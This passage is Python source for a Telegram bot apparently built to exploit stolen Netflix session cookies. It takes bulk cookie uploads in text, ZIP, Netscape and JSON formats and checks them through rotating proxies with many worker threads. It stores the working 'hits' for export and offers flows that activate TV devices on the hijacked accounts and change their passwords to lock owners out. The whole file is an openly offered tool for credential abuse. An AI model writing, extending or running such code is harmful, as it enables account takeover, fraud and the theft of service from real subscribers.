        await q.answer("Sending cookie…")
        await q.message.reply_text(
            f"🍪 <b>Clean Cookie</b>\n<code>{esc(hit.cookie)}</code>",
            parse_mode=ParseMode.HTML,
        )
        await q.message.reply_text(
            f"🧾 <b>Netscape</b>\n<pre>{esc(format_netscape_cookie(hit.cookie))}</pre>",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "open":
        url = (
            hit.login_url
            if hit.login_url and hit.login_url != "N/A"
            else "https://www.netflix.com/login"
        )
        await q.answer()
        await q.message.reply_text(f"🔗 {url}", disable_web_page_preview=True)
        return

    if action == "tv":
        ST.flows[uid] = {"type": "tv", "step": "await_code", "hits": [hit]}
        await q.answer("TV flow started")
        await q.message.reply_text(
            f"📺 <b>TV Activation</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Account: <code>{esc(hit.email)}</code>\n\n"
            "Send the numeric TV code (e.g. <code>12345678</code>).\n"
            "<i>Send /cancel to abort.</i>",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "pw":
        ST.flows[uid] = {
            "type": "pw", "step": "await_old",
            "hit": hit, "old": None, "new": None,
        }
        await q.answer("Password flow started")
        await q.message.reply_text(
            f"🔐 <b>Password Change</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Account: <code>{esc(hit.email)}</code>\n\n"
            "Send the <b>current password</b>.\n"
            "<i>Your message will be auto-deleted after reading.</i>\n\n"
            "Send /cancel to abort.",
            parse_mode=ParseMode.HTML,
        )
        return

    await q.answer()


# ===== TV FLOW =====
@restricted
async def cmd_tv(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    hits = ST.recent_hits_with_ids(30)
    if not hits:
        await update.effective_message.reply_text("📺 No hits yet. Run a check first.")
        return
    buttons = [
        [InlineKeyboardButton(
            f"{h.email} — {h.plan}", callback_data=f"tvpick:{hid}"
        )]
        for hid, h in hits
    ]
    await update.effective_message.reply_text(
        "📺 <b>TV Activation</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━━\nPick a cookie:",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(buttons),
    )


async def on_tv_pick(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    hid = int(q.data.split(":")[1])
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired", show_alert=True)
        return
    ST.flows[uid] = {"type": "tv", "step": "await_code", "hits": [hit]}
    await q.edit_message_text(
        f"📺 Send numeric TV code for <code>{esc(hit.email)}</code>.\n\n"
        "Send /cancel to abort.",
        parse_mode=ParseMode.HTML,
    )


async def _heartbeat(msg, text: str):
    while True:
        await asyncio.sleep(6)
        try:
            await msg.edit_text(text, parse_mode=ParseMode.HTML)
        except TelegramError:
            pass


async def _run_tv(update, ctx, hits, code: str):
    msg = await update.effective_message.reply_text(
        f"⏳ <b>Activating</b> <code>{code}</code>\n"
        f"<i>Testing {len(hits)} cookie(s)…</i>",
        parse_mode=ParseMode.HTML,
    )
    hb = asyncio.create_task(
        _heartbeat(msg, f"⏳ Still trying {len(hits)} cookie(s)…")
    )
    try:
        success, message, email = await asyncio.to_thread(
            tv_activate,
            [(h.email, h.cookie) for h in hits],
            code, ST.proxy_pool, None, None,
        )
    finally:
        hb.cancel()
        with contextlib.suppress(Exception):
            await hb

    if success:
        await msg.edit_text(
            f"✅ <b>Success!</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━━\n{esc(message)}",
            parse_mode=ParseMode.HTML,
        )
    else:
        await msg.edit_text(
            f"❌ <b>Failed</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━━\n{esc(message)}",
            parse_mode=ParseMode.HTML,
        )


# ===== PASSWORD FLOW =====
@restricted
async def cmd_password(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    hits = ST.recent_hits_with_ids(30)
    if not hits:
        await update.effective_message.reply_text("🔐 No hits yet. Run a check first.")
        return
    buttons = [
        [InlineKeyboardButton(
            f"{h.email} — {h.plan}", callback_data=f"pwpick:{hid}"
        )]
        for hid, h in hits
    ]
    await update.effective_message.reply_text(
        "🔐 <b>Password Change</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━━\nPick a cookie:",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(buttons),
    )


async def on_pw_pick(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    hid = int(q.data.split(":")[1])
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired", show_alert=True)
        return
    ST.flows[uid] = {
        "type": "pw", "step": "await_old",
        "hit": hit, "old": None, "new": None,
    }
    await q.edit_message_text(
        f"🔐 Password change for <code>{esc(hit.email)}</code>\n\n"
        "Send the <b>current password</b>.\n"
        "<i>Your message will be deleted after reading.</i>\n\n"
        "Send /cancel to abort.",
        parse_mode=ParseMode.HTML,
    )


async def _run_pw(update, ctx, hit, old, new):
    msg = await update.effective_message.reply_text(
        "⏳ <b>Changing password…</b>", parse_mode=ParseMode.HTML
    )
    parsed = auto_parse_cookies(hit.cookie)
    nfid = parsed.get("NetflixId", "")
    if not nfid:
        await msg.edit_text("❌ Could not extract NetflixId from cookie.")
        return
    proxy = ST.proxy_pool.get() if ST.proxy_pool.has else None
    success, message = await asyncio.to_thread(
        change_password, nfid, old, new, proxy
    )
    if success:
        await msg.edit_text(f"✅ <b>Success!</b>\n{esc(message)}",
                            parse_mode=ParseMode.HTML)
    else:
        await msg.edit_text(f"❌ <b>Failed</b>\n{esc(message)}",
                            parse_mode=ParseMode.HTML)


# ===== MENU DISPATCHER =====
async def menu_check(update, ctx):
    await update.effective_message.reply_text(
        "🍿 <b>Start a Check</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "Send:\n"
        "• 📁 <b>.txt / .zip file</b> — cookies (nested ZIP ok)\n"
        "• 📋 <b>Cookie</b> — paste directly\n"
        "• 💬 <b>Reply</b> with <code>/check</code>\n\n"
        "<b>Current settings</b>\n"
        f"👥 Workers: <b>{ST.default_threads}</b>\n"
        f"🔄 Retries: <b>{ST.default_retries}</b>\n"
        f"🌐 Proxies: <b>{ST.proxy_pool.alive_count if ST.proxy_pool.has else 'direct'}</b>",
        parse_mode=ParseMode.HTML,
    )


async def menu_settings(update, ctx):
    await update.effective_message.reply_text(
        "⚙️ <b>Settings</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"👥 <b>Workers</b>: {ST.default_threads}\n"
        f"    <i>Max: {MAX_THREADS}</i>\n"
        f"🔄 <b>Retries</b>: {ST.default_retries}\n"
        f"📦 <b>Max cookies/job</b>: {MAX_COOKIES_PER_JOB}\n\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "<b>Commands</b>\n"
        "<code>/threads N</code> — set workers\n"
        "<code>/retries N</code> — set retries\n"
        "<code>/clearhits</code> — clear hit DB",
        parse_mode=ParseMode.HTML,
    )


async def handle_menu_button(update, ctx, text: str):
    if text == MENU_CHECK:
        await menu_check(update, ctx)
    elif text == MENU_PROXIES:
        await menu_proxies(update, ctx)
    elif text == MENU_SETTINGS:
        await menu_settings(update, ctx)
    elif text == MENU_STATUS:
        await cmd_status(update, ctx)
    elif text == MENU_HITS:
        await cmd_hits(update, ctx)
    elif text == MENU_EXPORT:
        await cmd_export(update, ctx)
    elif text == MENU_TV:
        await cmd_tv(update, ctx)
    elif text == MENU_PASSWORD:
        await cmd_password(update, ctx)
    elif text == MENU_HELP:
        await cmd_start(update, ctx)


# ===== GENERIC HANDLERS =====
@restricted
async def handle_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.effective_message
    uid = update.effective_user.id

    texts = await extract_raw_texts(msg)
    if not texts:
        await msg.reply_text("❌ Unsupported, empty, or too large file.")
        return
    combined = "\n\n".join(texts)

    flow = ST.flows.get(uid)
    if flow and flow.get("type") == "proxy_upload":
        ST.flows.pop(uid, None)
        await load_proxies_from_text(msg, combined)
        return

    # Auto-detect proxy file
    if is_proxy_list_text(combined) and not any(
        k in combined for k in ("NetflixId=", "nfvdid=", "Email:", "Cookie:")
    ):
        await load_proxies_from_text(msg, combined)
        return

    cookies = []
    for t in texts:
        cookies.extend(extract_all_cookies_from_text(t))
    cookies = dedupe(cookies)

    if not cookies:
        await msg.reply_text(
            "❌ No valid cookies found in that file/ZIP.\n"
            "Checked formats: Email blocks, Netscape multiline, JSON, combo, header."
        )
        return

    await launch_job(update, ctx, cookies)


@restricted
async def handle_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.effective_message
    uid = update.effective_user.id
    text = (msg.text or "").strip()
    if not text:
        return

    # 1. Menu buttons
    if text in MENU_BUTTONS:
        if uid in ST.flows:
            ST.flows.pop(uid, None)
            with contextlib.suppress(TelegramError):
                await msg.reply_text(
                    "⚡ Flow cancelled — switching to menu.",
                    parse_mode=ParseMode.HTML,
                )
        await handle_menu_button(update, ctx, text)
        return

    # 2. Active flows
    flow = ST.flows.get(uid)
    if flow:
        if flow["type"] == "proxy_upload":
            ST.flows.pop(uid, None)
            await load_proxies_from_text(msg, text)
            return

        if flow["type"] == "tv" and flow["step"] == "await_code":
            code = re.sub(r"\D", "", text)[:12]
            if not code:
                await msg.reply_text(
                    "❌ Send digits only (e.g. <code>12345678</code>).",
                    parse_mode=ParseMode.HTML,
                )
                return
            ST.flows.pop(uid, None)
            await _run_tv(update, ctx, flow["hits"], code)
            return

        if flow["type"] == "pw":
            if flow["step"] == "await_old":
                flow["old"] = text
                flow["step"] = "await_new"
                with contextlib.suppress(TelegramError):
                    await msg.delete()
                await update.effective_chat.send_message(
                    "Now send the <b>new password</b>.\n"
                    "<i>Your message will be deleted after reading.</i>\n\n"
                    "Send /cancel to abort.",
                    parse_mode=ParseMode.HTML,
                )
                return
            if flow["step"] == "await_new":
                flow["new"] = text
                with contextlib.suppress(TelegramError):
                    await msg.delete()
                ST.flows.pop(uid, None)
                await _run_pw(update, ctx, flow["hit"], flow["old"], text)
                return

    # 3. Proxy list pasted directly
    if is_proxy_list_text(text) and not any(
        k in text for k in ("NetflixId=", "nfvdid=", "Email:", "Cookie:")
    ):
        await load_proxies_from_text(msg, text)
        return

    # 4. Cookie paste / block
    looks_like_cookie = (
        "NetflixId=" in text
        or "nfvdid=" in text
        or "|NetflixId" in text
        or '"NetflixId"' in text
        or '"netflixid"' in text.lower()
        or (".netflix.com" in text and ("TRUE" in text or "FALSE" in text))
        or ("Email:" in text and ("Cookie" in text or ".netflix.com" in text))
    )
    if looks_like_cookie:
        cookies = extract_all_cookies_from_text(text)
        if cookies:
            await launch_job(update, ctx, cookies)
            return
        await msg.reply_text("❌ Could not parse cookie from that message.")


async def on_error(update, ctx):
    log.exception("Unhandled error", exc_info=ctx.error)


# ===== BOOTSTRAP =====
async def post_init(app):
    init_db(DB_PATH)
    loop = asyncio.get_running_loop()
    loop.set_default_executor(
        ThreadPoolExecutor(max_workers=MAX_THREADS, thread_name_prefix="chk")
    )
    await app.bot.set_my_commands([
        ("start", "🏠 Main menu"),
        ("check", "🍿 Start a check"),
        ("proxies", "🌐 Manage proxies"),
        ("status", "📊 Job status"),
        ("stop", "🛑 Stop job"),
        ("hits", "🏆 Recent hits"),
        ("export", "📥 Download hits ZIP"),
        ("tv", "📺 TV activation"),
        ("password", "🔐 Change password"),
        ("threads", "👥 Set workers"),
        ("retries", "🔄 Set retries"),
        ("clearhits", "🧹 Clear hits DB"),
        ("cancel", "❌ Cancel active flow"),
        ("id", "👤 Your ID"),
    ])
    if ALLOWED_USER_IDS:
        log.info("Restricted mode. allowlist=%s", sorted(ALLOWED_USER_IDS))
    else:
        log.info("🔓 OPEN MODE — all users allowed")


def main():
    if not TOKEN:
        raise SystemExit("TELEGRAM_BOT_TOKEN not set")

    app = (
        ApplicationBuilder()
        .token(TOKEN)
        .concurrent_updates(True)
        .post_init(post_init)
        .build()
    )

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("id", cmd_id))
    app.add_handler(CommandHandler("check", cmd_check))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CommandHandler("threads", cmd_threads))
    app.add_handler(CommandHandler("retries", cmd_retries))
    app.add_handler(CommandHandler("proxies", cmd_proxies))
    app.add_handler(CommandHandler("proxy", cmd_proxies))
    app.add_handler(CommandHandler("hits", cmd_hits))
    app.add_handler(CommandHandler("export", cmd_export))
    app.add_handler(CommandHandler("clearhits", cmd_clearhits))
    app.add_handler(CommandHandler("tv", cmd_tv))
    app.add_handler(CommandHandler("password", cmd_password))

    app.add_handler(CallbackQueryHandler(on_hit_action, pattern=r"^h:"))
    app.add_handler(CallbackQueryHandler(on_tv_pick, pattern=r"^tvpick:"))
    app.add_handler(CallbackQueryHandler(on_pw_pick, pattern=r"^pwpick:"))
    app.add_handler(CallbackQueryHandler(on_proxy_action, pattern=r"^px:"))

    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    app.add_error_handler(on_error)

    log.info("Starting polling…")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
